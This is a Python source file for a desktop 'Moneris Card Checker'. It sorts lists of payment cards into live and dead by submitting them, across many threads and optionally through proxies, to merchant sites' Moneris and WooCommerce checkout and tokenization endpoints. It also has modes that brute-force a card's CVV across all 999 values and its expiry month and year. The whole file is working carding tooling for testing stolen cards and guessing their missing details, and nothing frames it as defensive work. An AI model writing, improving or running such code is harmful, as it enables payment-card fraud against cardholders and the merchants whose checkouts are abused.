"""Moneris Card Checker — MCO, WC Direct, WC PayPage, HT with CVV/MMYY brute force."""
import os, sys, random, threading, time, re
from concurrent.futures import ThreadPoolExecutor, as_completed
import customtkinter as ctk

_BASE = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
if _BASE not in sys.path: sys.path.insert(0, _BASE)

from app.utils import (RED, RED_HOVER, BG_DARK, BG_CARD, BORDER, FG_WHITE, FG_DIM, FG_GREEN, FG_RED,
                        FONT, FONT_SMALL, FONT_MONO, FONT_TITLE,
                        make_red_button, make_button, make_entry, make_label, make_results_box,
                        ThreadedTask, ThrottledWriter, ProxyToggle, load_file_dialog)
from app.database import get_apis_by_gateway

_RESP_LABELS = {
    '001': 'APPROVED', '002': 'APPROVED (call)', '003': 'APPROVED',
    '005': 'APPROVED', '008': 'APPROVED', '027': 'APPROVED',
    '050': 'DECLINED', '051': 'EXPIRED', '052': 'PIN retries exceeded',
    '053': 'No sharing', '054': 'No cheque', '055': 'Incorrect PIN',
    '056': 'No card record', '057': 'Not permitted', '058': 'WRONG EXPIRY',
    '059': 'Suspected fraud', '060': 'Restricted card', '061': 'Exceeds limit',
    '062': 'Restricted card', '063': 'Security violation', '065': 'Exceeds freq limit',
    '075': 'PIN tries exceeded', '076': 'Reversal', '077': 'Reversal',
    '079': 'Already reversed', '080': 'Bad date', '200': 'DO NOT HONOUR',
    '475': 'Invalid expiry', '476': 'Not permitted', '481': 'DECLINED',
    '482': 'EXPIRED', '489': 'Invalid CVV', '490': 'DECLINED',
    '800': 'Bad network', '801': 'Timeout', '802': 'System error',
    '809': 'Format error', '810': 'Bad card length', '811': 'Invalid card',
    '821': 'Bad terminal', '877': 'Bad PIN pad', '878': 'PIN not changed',
    '881': 'Auth error', '889': 'Invalid term ID', '898': 'Bad txn type',
    '900': 'Host not avail', '901': 'Invalid issuer', '902': 'Resp invalid',
    '903': 'Card type mismatch', '904': 'Surcharge declined',
    '907': 'Host not avail', '908': 'Host not avail',
    '940': 'Invalid order', '941': 'Already reversed', '942': 'Already completed',
    '943': 'Invalid combination', '944': 'Session invalid', '945': 'Duplicate txn',
}


def _fmt_card(line):
    parts = line.strip().replace(' ', '').split('|')
    if len(parts) < 4 or len(parts[0]) < 13: return None
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    if len(mm) == 1: mm = '0' + mm
    if len(yy) == 4: yy = yy[2:]
    return cc, mm, yy, cvv


class MonerisCardTool(ctk.CTkFrame, ThrottledWriter):
    def __init__(self, master, log_panel):
        super().__init__(master, fg_color='#0d0d0d')
        self.log = log_panel
        self._task = None

        make_label(self, text="Moneris Card Checker", font=FONT_TITLE).pack(anchor='w', pady=(0, 8))

        api_row = ctk.CTkFrame(self, fg_color='transparent')
        api_row.pack(fill='x', pady=(0, 6))
        make_label(api_row, text="API:").pack(side='left', padx=(0, 5))
        self._apis = get_apis_by_gateway('moneris')
        api_names = [self._fmt(a) for a in self._apis] if self._apis else ["No APIs"]
        self.api_combo = ctk.CTkComboBox(api_row, values=api_names, font=FONT, width=500,
                                          fg_color='#1a1a1a', border_color='#333',
                                          dropdown_fg_color='#1a1a1a')
        self.api_combo.pack(side='left', padx=(0, 8))
        ctk.CTkButton(api_row, text="Refresh", font=FONT_SMALL, fg_color='#333',
                       hover_color='#444', width=70, command=self._refresh_apis).pack(side='left')

        # cards input
        cards_frame = ctk.CTkFrame(self, fg_color='transparent')
        cards_frame.pack(fill='both', expand=True, pady=(0, 4))
        left = ctk.CTkFrame(cards_frame, fg_color='transparent')
        left.pack(side='left', fill='both', expand=True, padx=(0, 6))
        make_label(left, text="Cards (cc|mm|yy|cvv):", font=FONT_SMALL).pack(anchor='w')
        self.card_text = ctk.CTkTextbox(left, font=FONT_MONO, fg_color='#0e0e0e', height=100)
        self.card_text.pack(fill='both', expand=True)

        right_p = ctk.CTkFrame(cards_frame, fg_color='transparent', width=240)
        right_p.pack(side='right', fill='y')
        right_p.pack_propagate(False)
        ctk.CTkButton(right_p, text="Load .txt", font=FONT_SMALL, fg_color='#333',
                       hover_color='#444', command=self._load_cards).pack(fill='x', pady=(8, 6))
        make_label(right_p, text="CVV brute (cc|mm|yy):", font=FONT_SMALL).pack(anchor='w', pady=(4, 2))
        self.cvv_entry = make_entry(right_p, placeholder="cc|mm|yy", width=220)
        self.cvv_entry.pack(fill='x')
        make_label(right_p, text="MM/YY brute (cc only):", font=FONT_SMALL).pack(anchor='w', pady=(4, 2))
        self.mmyy_entry = make_entry(right_p, placeholder="5521010172677856", width=220)
        self.mmyy_entry.pack(fill='x')

        # settings row
        settings = ctk.CTkFrame(self, fg_color='transparent')
        settings.pack(fill='x', pady=(4, 4))
        make_label(settings, text="Threads:").pack(side='left', padx=(0, 5))
        self.thread_slider = ctk.CTkSlider(settings, from_=1, to=20, number_of_steps=19, width=110)
        self.thread_slider.set(5)
        self.thread_slider.pack(side='left', padx=(0, 3))
        self.thread_lbl = ctk.CTkLabel(settings, text="5", font=FONT_SMALL, text_color=FG_DIM, width=30)
        self.thread_lbl.pack(side='left', padx=(0, 8))
        self.thread_slider.configure(command=lambda v: self.thread_lbl.configure(text=str(int(v))))
        self.proxy_toggle = ProxyToggle(settings)
        self.proxy_toggle.pack(side='left', padx=(6, 0))

        # buttons
        btn_row = ctk.CTkFrame(self, fg_color='transparent')
        btn_row.pack(fill='x', pady=(4, 4))
        self.bulk_btn = make_red_button(btn_row, "Bulk Check", command=lambda: self._start('bulk'))
        self.bulk_btn.pack(side='left', padx=(0, 6))
        self.cvv_btn = make_red_button(btn_row, "Validate CVV", command=lambda: self._start('cvv'))
        self.cvv_btn.pack(side='left', padx=(0, 6))
        self.mmyy_btn = make_red_button(btn_row, "Validate MM/YY", command=lambda: self._start('mmyy'))
        self.mmyy_btn.pack(side='left', padx=(0, 6))
        self.stop_btn = ctk.CTkButton(btn_row, text="Stop", font=FONT, fg_color='#333',
                                       hover_color='#444', command=self._stop, state='disabled')
        self.stop_btn.pack(side='left')

        self.progress = ctk.CTkProgressBar(self, progress_color=RED, fg_color='#222')
        self.progress.set(0)
        self.progress.pack(fill='x', pady=(2, 2))
        self.counter_lbl = make_label(self, text="Ready", font=FONT_SMALL)
        self.counter_lbl.pack(anchor='w')
        self.results = ctk.CTkTextbox(self, font=FONT_MONO, fg_color='#0e0e0e', text_color=FG_WHITE,
                                       state='disabled', height=120)
        self.results.pack(fill='both', expand=True, pady=(4, 0))
        self._tw_init(self.results, self.counter_lbl, self.progress)

    def _write(self, text): self._tw_write(text)
    def _update_counter(self, text): self._tw_set_counter(text)
    def _update_progress(self, val): self._tw_set_progress(val)

    def _done(self):
        self._tw_flush_now()
        try:
            self.after(0, lambda: self._set_buttons(True))
            self.after(0, lambda: self.stop_btn.configure(state='disabled'))
        except: pass

    def _set_buttons(self, enabled):
        st = 'normal' if enabled else 'disabled'
        for b in [self.bulk_btn, self.cvv_btn, self.mmyy_btn]: b.configure(state=st)

    @staticmethod
    def _fmt(a):
        plat = (a.get('platform') or 'unknown').upper()
        itype = (a.get('integration_type') or 'unknown').upper()
        tag = f'MON:{itype}' if itype != 'UNKNOWN' else 'MON'
        return f"#{a['id']} {a['site']} [{tag}] [{plat}]"

    def _refresh_apis(self):
        self._apis = get_apis_by_gateway('moneris')
        names = [self._fmt(a) for a in self._apis] if self._apis else ["No APIs"]
        self.api_combo.configure(values=names)
        if names: self.api_combo.set(names[0])
        self.log.log(f"Refreshed. {len(self._apis)} Moneris APIs.")

    def _get_api(self):
        if not self._apis: return None
        sel = self.api_combo.get()
        try:
            aid = int(sel.split('#')[1].split(' ')[0])
            for a in self._apis:
                if a['id'] == aid: return a
        except: pass
        return self._apis[0] if self._apis else None

    def _load_cards(self):
        lines = load_file_dialog("Select cards .txt")
        if lines:
            self.card_text.delete('1.0', 'end')
            self.card_text.insert('1.0', '\n'.join(lines))
            self.log.log(f"Loaded {len(lines)} cards")

    def _start(self, mode):
        if self._task and self._task.running: return
        api = self._get_api()
        if not api:
            self.log.log("No Moneris API selected.")
            return
        self.log.clear()
        self.progress.set(0)
        self._set_buttons(False)
        self.stop_btn.configure(state='normal')
        threads = int(self.thread_slider.get())
        use_proxy = self.proxy_toggle.is_on()
        bulk_raw = self.card_text.get('1.0', 'end').strip()
        cvv_raw = self.cvv_entry.get().strip()
        mmyy_raw = self.mmyy_entry.get().strip()
        self._task = ThreadedTask(self._run, on_done=self._done,
                                  mode=mode, api=api, threads=threads,
                                  use_proxy=use_proxy, bulk_raw=bulk_raw,
                                  cvv_raw=cvv_raw, mmyy_raw=mmyy_raw)
        self._task.start()

    def _stop(self):
        if self._task: self._task.stop()
        self._done()
        self._update_counter("Stopped")

    def _run(self, mode, api, threads, use_proxy, bulk_raw, cvv_raw, mmyy_raw, stop_flag=None):
        from app.settings import get_proxy_formatted
        from moneris import (mco_get_ticket, mco_page_load, mco_process_payment,
                             wc_moneris_checkout, wc_moneris_paypage_checkout,
                             tokenize_card, mmyy_to_yymm, CVD_CODES, _resp_category,
                             moneris_get_session, moneris_check_card)

        proxy = get_proxy_formatted() if use_proxy else None
        site = api['site']
        itype = (api.get('integration_type') or 'unknown').lower()
        identifier = api.get('profile_id') or api.get('token') or ''
        platform = (api.get('platform') or 'unknown').lower()

        def _mco_check_card(pan, exp_mmyy, cvv):
            preload = identifier if identifier.startswith('http') else f'https://{site}'
            ticket, err = mco_get_ticket(preload, proxy_str=proxy)
            if not ticket:
                return {'status': 'ERROR', 'message': err or 'no_ticket', 'response_code': '', 'cvd_result': '', 'cvd_meaning': '', 'merchant': ''}
            config = mco_page_load(ticket, proxy_str=proxy)
            ct = 'complete'
            if config:
                ct = config.get('config', {}).get('chkt_checkout_type', 'complete')
            return mco_process_payment(ticket, pan, exp_mmyy, cvv, checkout_type=ct, proxy_str=proxy)

        def _wc_check_card(pan, exp_mmyy, cvv):
            return wc_moneris_checkout(site, pan, exp_mmyy, cvv, proxy_str=proxy)

        def _pp_check_card(pan, exp_mmyy, cvv):
            return wc_moneris_paypage_checkout(site, pan, exp_mmyy, cvv, proxy_str=proxy)

        def _ht_check_card(pan, exp_mmyy, cvv):
            pid = identifier if identifier and not identifier.startswith('http') else ''
            if not pid: return {'status': 'ERROR', 'message': 'no_profile_id'}
            r = tokenize_card(pid, pan, mmyy_to_yymm(exp_mmyy), proxy_str=proxy)
            tag = 'APPROVED' if r['success'] else 'DECLINED'
            return {'status': tag, 'message': r['message'], 'response_code': r['code'], 'cvd_result': '', 'cvd_meaning': '', 'merchant': ''}

        _uni_session = [None]
        _uni_lock = threading.Lock()

        def _universal_check(pan, exp_mmyy, cvv):
            with _uni_lock:
                if not _uni_session[0] or not _uni_session[0].get('ok'):
                    self._write(f"  Setting up session for {site}...")
                    _uni_session[0] = moneris_get_session(site, proxy_str=proxy)
                    if not _uni_session[0].get('ok'):
                        reason = _uni_session[0].get('reason', 'session_fail')
                        return {'status': 'ERROR', 'message': f'session_fail({reason})'}
                    self._write(f"  Session ready: {_uni_session[0].get('type', '?')}")
                sess = _uni_session[0]
            result = moneris_check_card(sess, pan, exp_mmyy, cvv, proxy_str=proxy)
            if result.get('status') == 'ERROR':
                msg = str(result.get('message', ''))
                if any(x in msg.lower() for x in ['nonce', 'expired', 'cart_empty', 'checkout_page']):
                    with _uni_lock:
                        _uni_session[0] = None
            return result

        # route to appropriate checker
        if itype in ('wc_mco', 'wc_hpp'):
            check_fn = _universal_check
        elif itype == 'mco':
            if identifier and identifier.startswith('http'):
                check_fn = _mco_check_card
            else:
                check_fn = _universal_check
        elif itype == 'wc_direct':
            check_fn = _wc_check_card
        elif itype == 'wc_paypage':
            check_fn = _pp_check_card
        elif itype == 'ht':
            check_fn = _ht_check_card
        else:
            check_fn = _universal_check

        method_name = {'mco': 'MCO', 'wc_direct': 'WC Direct', 'wc_paypage': 'WC PayPage',
                       'ht': 'HT', 'wc_mco': 'WC MCO', 'wc_hpp': 'WC HPP'}.get(itype, 'Universal')

        def _format_result(r, card_label):
            status = r.get('status', 'ERROR')
            merchant = r.get('merchant', '')
            card_type = r.get('card_type', '')
            approval = r.get('approval_code', '')
            error = r.get('error', '')
            msg = r.get('message', error)
            is_3ds = '3ds' in str(error).lower() or '3ds' in str(msg).lower()

            if status == 'APPROVED':
                tag = '[LIVE]'
            elif status == 'DECLINED':
                tag = '[DEAD] [3DS]' if is_3ds else '[DEAD]'
            else:
                tag = '[ERROR]'

            parts = [f'{tag} {card_label}']
            if card_type: parts.append(card_type)
            if merchant: parts.append(merchant)
            if approval and status == 'APPROVED': parts.append(f'auth:{approval}')
            if msg and status == 'ERROR': parts.append(str(msg)[:80])
            if is_3ds and not merchant: parts.append('3DS required')
            return ' | '.join(parts)

        if mode == 'bulk':
            cards = []
            for line in bulk_raw.split('\n'):
                c = _fmt_card(line.strip())
                if c: cards.append(c)
            if not cards:
                self.log.log("No valid cards.")
                return
            total = len(cards)
            self._write(f"Checking {total} cards on {site}")
            self._write(f"Method: {method_name} | Platform: {platform}")
            self._write(f"Identifier: {identifier[:80]}")
            self._write(f"Threads: {threads} | Proxy: {'ON' if proxy else 'OFF'}\n")

            live, dead, errors = 0, 0, 0
            lock = threading.Lock()
            done_count = [0]

            def _worker(card):
                cc, mm, yy, cvv = card
                exp = mm + yy
                r = check_fn(cc, exp, cvv)
                return r

            with ThreadPoolExecutor(max_workers=threads) as ex:
                futs = {ex.submit(_worker, c): c for c in cards}
                for fut in as_completed(futs):
                    if stop_flag and stop_flag.is_set(): break
                    card = futs[fut]
                    cc, mm, yy, cvv = card
                    with lock:
                        done_count[0] += 1
                        d = done_count[0]
                    try:
                        r = fut.result()
                        label = f'{cc}|{mm}|{yy}|{cvv}'
                        line = _format_result(r, label)
                        self._write(f'  {line}')
                        s = r.get('status', '')
                        if s == 'APPROVED':
                            live += 1
                            self.log.log(f"[LIVE] {cc[:6]}****")
                        elif s == 'DECLINED':
                            dead += 1
                        else:
                            errors += 1
                    except Exception as e:
                        errors += 1
                        self._write(f'  [ERROR] {cc}|{mm}|{yy}|{cvv} | {str(e)[:60]}')
                    self._update_counter(f"[{d}/{total}] L:{live} D:{dead} E:{errors}")
                    self._update_progress(d / total)

            self._write(f"\nDone. {live} live, {dead} dead, {errors} errors out of {total}")
            self._update_counter(f"Done. {live} live, {dead} dead, {errors} err / {total}")

        elif mode == 'cvv':
            parts = cvv_raw.replace(' ', '').split('|')
            if len(parts) < 3 or len(parts[0]) < 13:
                self.log.log("Enter cc|mm|yy in CVV field.")
                return
            card, mm, yy = parts[0], parts[1], parts[2]
            if len(mm) == 1: mm = '0' + mm
            if len(yy) == 4: yy = yy[2:]
            exp = mm + yy

            self._write(f"CVV brute force on {site} ({method_name})")
            self._write(f"Card: {card[:6]}****|{mm}|{yy}\n")

            cvv_list = list(range(1, 1000))
            random.shuffle(cvv_list)
            found = []
            done_c, errors_c, dead_c = [0], [0], [0]
            lock = threading.Lock()

            def _test_cvv(cvv_int):
                cvv = f'{cvv_int:03d}'
                r = check_fn(card, exp, cvv)
                return cvv, r

            BATCH = min(threads, 10)
            for batch_start in range(0, len(cvv_list), BATCH):
                if stop_flag and stop_flag.is_set(): break
                if found: break
                batch = cvv_list[batch_start:batch_start + BATCH]
                with ThreadPoolExecutor(max_workers=BATCH) as ex:
                    futs = {ex.submit(_test_cvv, i): i for i in batch}
                    for fut in as_completed(futs):
                        if stop_flag and stop_flag.is_set(): break
                        with lock: done_c[0] += 1
                        try:
                            cvv, r = fut.result()
                            status = r.get('status', 'ERROR')
                            merchant = r.get('merchant', '')

                            if status == 'APPROVED':
                                found.append(cvv)
                                self._write(f"  [LIVE] {card[-4:]}|{mm}/{yy}|{cvv} | APPROVED {merchant}")
                                self.log.log(f"LIVE CVV: {cvv}")
                                stop_flag.set()
                                break
                            elif status == 'DECLINED':
                                dead_c[0] += 1
                                self._write(f"  [DEAD] {card[-4:]}|{mm}/{yy}|{cvv} | {merchant}")
                            elif status == 'ERROR':
                                errors_c[0] += 1
                                msg = r.get('message', r.get('error', ''))[:50]
                                self._write(f"  [ERR ] {card[-4:]}|{mm}/{yy}|{cvv} | {msg}")
                            else:
                                dead_c[0] += 1
                        except Exception:
                            errors_c[0] += 1
                        self._update_counter(f"CVV: {done_c[0]}/999 | LIVE:{len(found)} DEAD:{dead_c[0]} ERR:{errors_c[0]}")
                        self._update_progress(done_c[0] / 999)

                if not found and not (stop_flag and stop_flag.is_set()):
                    time.sleep(0.3)

            if found:
                self._write(f"\nLIVE CVV: {found[0]} for {card[:6]}****|{mm}|{yy}")
            else:
                self._write(f"\nNo valid CVV in {done_c[0]} attempts.")
            self._update_counter(f"CVV done. {len(found)} LIVE / {dead_c[0]} DEAD / {errors_c[0]} ERR")

        elif mode == 'mmyy':
            card = mmyy_raw.replace(' ', '')
            if len(card) < 13:
                self.log.log("Enter card number in MM/YY field.")
                return

            self._write(f"MM/YY brute force on {site} ({method_name})")
            self._write(f"Card: {card[:6]}****\n")

            combos = [(f'{m:02d}', f'{y:02d}') for y in range(26, 38) for m in range(1, 13)]
            random.shuffle(combos)
            total = len(combos)
            found = []
            done_c, errors_c, dead_c = [0], [0], [0]
            lock = threading.Lock()

            def _test_mmyy(mm, yy):
                cvv = f'{random.randint(1,999):03d}'
                exp = mm + yy
                r = check_fn(card, exp, cvv)
                return mm, yy, cvv, r

            BATCH = min(threads, 10)
            for batch_start in range(0, len(combos), BATCH):
                if stop_flag and stop_flag.is_set(): break
                batch = combos[batch_start:batch_start + BATCH]
                with ThreadPoolExecutor(max_workers=BATCH) as ex:
                    futs = {ex.submit(_test_mmyy, m, y): (m, y) for m, y in batch}
                    for fut in as_completed(futs):
                        if stop_flag and stop_flag.is_set(): break
                        with lock: done_c[0] += 1
                        try:
                            mm, yy, cvv, r = fut.result()
                            status = r.get('status', 'ERROR')
                            merchant = r.get('merchant', '')
                            err = r.get('error', '')

                            if status == 'APPROVED':
                                found.append(f'{mm}/{yy}')
                                self._write(f"  [LIVE] {card[-4:]}|{mm}/{yy} | APPROVED {merchant}")
                                self.log.log(f"LIVE MM/YY: {mm}/{yy}")
                            elif status == 'DECLINED':
                                found.append(f'{mm}/{yy}')
                                self._write(f"  [LIVE] {card[-4:]}|{mm}/{yy} | DECLINED {merchant} — expiry valid")
                                self.log.log(f"LIVE MM/YY: {mm}/{yy} (declined = expiry ok)")
                            elif status == 'ERROR':
                                if 'validate_fail' in str(err):
                                    dead_c[0] += 1
                                    self._write(f"  [DEAD] {card[-4:]}|{mm}/{yy} | validation failed")
                                else:
                                    errors_c[0] += 1
                                    self._write(f"  [ERR ] {card[-4:]}|{mm}/{yy} | {str(err)[:50]}")
                            else:
                                dead_c[0] += 1
                        except Exception:
                            errors_c[0] += 1
                        self._update_counter(f"MM/YY: {done_c[0]}/{total} | LIVE:{len(found)} DEAD:{dead_c[0]} ERR:{errors_c[0]}")
                        self._update_progress(done_c[0] / total)

                if not (stop_flag and stop_flag.is_set()):
                    time.sleep(0.3)

            if found:
                self._write(f"\nValid MM/YY: {', '.join(found)}")
            else:
                self._write(f"\nNo valid MM/YY in {done_c[0]} combos.")
            self._update_counter(f"MM/YY done. {len(found)} LIVE / {dead_c[0]} DEAD / {errors_c[0]} ERR")
